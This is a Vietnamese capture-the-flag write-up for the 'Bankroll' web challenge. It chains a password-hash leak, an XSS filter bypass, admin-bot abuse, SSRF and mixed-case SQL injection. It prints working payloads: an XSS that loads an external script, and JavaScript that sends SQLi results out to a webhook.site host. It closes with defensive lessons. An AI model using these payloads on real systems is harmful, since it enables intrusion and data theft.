# [Write-up] Bankroll - Web Challenge

## 1. Tóm tắt kịch bản (Exploit Chain)
Bài lab mô phỏng một chuỗi tấn công phức tạp bao gồm các bước:
1.  **Information Leakage:** Khai thác lỗi rò rỉ mã băm mật khẩu tại endpoint `/forgot-password`.
2.  **User Fuzzing & Hash Cracking:** Tìm username hợp lệ và bẻ khóa mật khẩu SHA256.
3.  **XSS Filter Bypass:** Vượt qua bộ lọc từ khóa XSS bằng lỗi Logic trong Regular Expression (`onerror =`).
4.  **Admin Bot Exploitation:** Lợi dụng Bot Admin để kích hoạt XSS.
5.  **SSRF (Server-Side Request Forgery):** Dùng quyền Admin để truy cập công cụ Diagnostics, thực hiện yêu cầu tới mạng nội bộ (`internal-app:8080`).
6.  **SQL Injection & WAF Bypass:** Khai thác lỗi SQLi tại ứng dụng nội bộ, bypass WAF bằng kỹ thuật Mixed Case.

---

## 2. Các bước thực hiện chi tiết

### Bước 1: Thu thập thông tin & Rò rỉ Hash
Kiểm tra file `main-app/app.py`, endpoint `/forgot-password` trả về toàn bộ thông tin người dùng bao gồm cả `password_hash` nếu tìm đúng username:
```python
return jsonify({'status': 'ok', 'account': {'username': user['username'], 'password_hash': user['password_hash'] ...}})
```
Tiến hành Fuzzing với wordlist (SecLists) tìm thấy user: **`zack`**.
*   **Hash:** `02d48447b8518150ec55ff678bc19372bedab79658e12bcbeb8023a400008df5`
*   **Cracked (SHA256):** `ryLis@1024`

### Bước 2: Khai thác XSS (Filter Bypass)
Hàm `sanitize_note` trong mã nguồn thực hiện lọc các sự kiện JavaScript bằng Regex:
```python
re.sub(r'on(load|error|...)=', '', content)
```
**Lỗ hổng:** Regex này chỉ khớp nếu dấu `=` nằm ngay sau tên sự kiện. Bằng cách thêm khoảng trắng (`onerror =`), ta có thể bypass hoàn toàn bộ lọc.
Do giới hạn 250 ký tự, ta dùng XSS để load một script từ bên ngoài (Webhook.site):
```html
<img src=x onerror ="s=document.createElement('script');s.src='https://webhook.site/your-id';document.body.appendChild(s)">
```

### Bước 3: SSRF & SQL Injection (Internal App)
Ứng dụng có một service chạy nội bộ tại cổng `8080`. Ta không thể truy cập trực tiếp từ Internet, nhưng Admin có quyền dùng tính năng `/devtools/fetch` (SSRF) để gọi tới nó.
Tại `internal-app`, tham số tìm kiếm `q` dính lỗi SQL Injection Union-Based. WAF tại đây chặn các từ khóa viết thường hoặc viết hoa toàn bộ:
```python
def is_bad_casing(word): return word.islower() or word.isupper()
```
**Bypass:** Sử dụng Mixed Case như `UnIoN SeLeCt`.

### Bước 4: Chắp nối Payload cuối (Final Payload)
Tạo script JS trên Webhook để điều khiển Bot Admin thực hiện chuỗi hành động:
1.  Admin Bot truy cập Dashboard và dính XSS.
2.  XSS thực hiện `POST` tới `/devtools/fetch`.
3.  Yêu cầu SSRF này gọi tới `http://127.0.0.1:8080/search?q=` kèm payload SQLi đã mã hóa URL.
4.  Kết quả (Flag) được gửi ngược về Webhook của kẻ tấn công.

**JavaScript Payload:**
```javascript
let payload = "a' UnIoN SeLeCt 1, secret, 3, 4 fRoM secrets wHeRe '1'='1";
let targetUrl = "http://127.0.0.1:8080/search?q=" + encodeURIComponent(payload);

fetch('/devtools/fetch', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ url: targetUrl })
})
.then(r => r.json())
.then(d => {
    fetch('https://webhook.site/your-id', {
        method: 'POST',
        body: JSON.stringify(d) 
    });
});
```

---

## 3. Kết quả
Kiểm tra Webhook, nhận được HTTP response từ mạng nội bộ:
*   **Flag:** `CIT{R3v3al_Th3_B@nkR0ll}`

## 4. Bài học rút ra
*   Không bao giờ trả về mã băm mật khẩu trong các API công khai.
*   Sử dụng thư viện Sanitization chuẩn (như DOMPurify) thay vì tự viết Regex để lọc XSS.
*   Cơ chế chặn từ khóa (Blacklist) bằng Casing rất yếu, nên sử dụng Parameterized Queries để chống SQLi.
*   Hạn chế tối đa các tính năng cho phép thực hiện Request từ Server (SSRF), nếu có cần whitelist IP/Port nghiêm ngặt.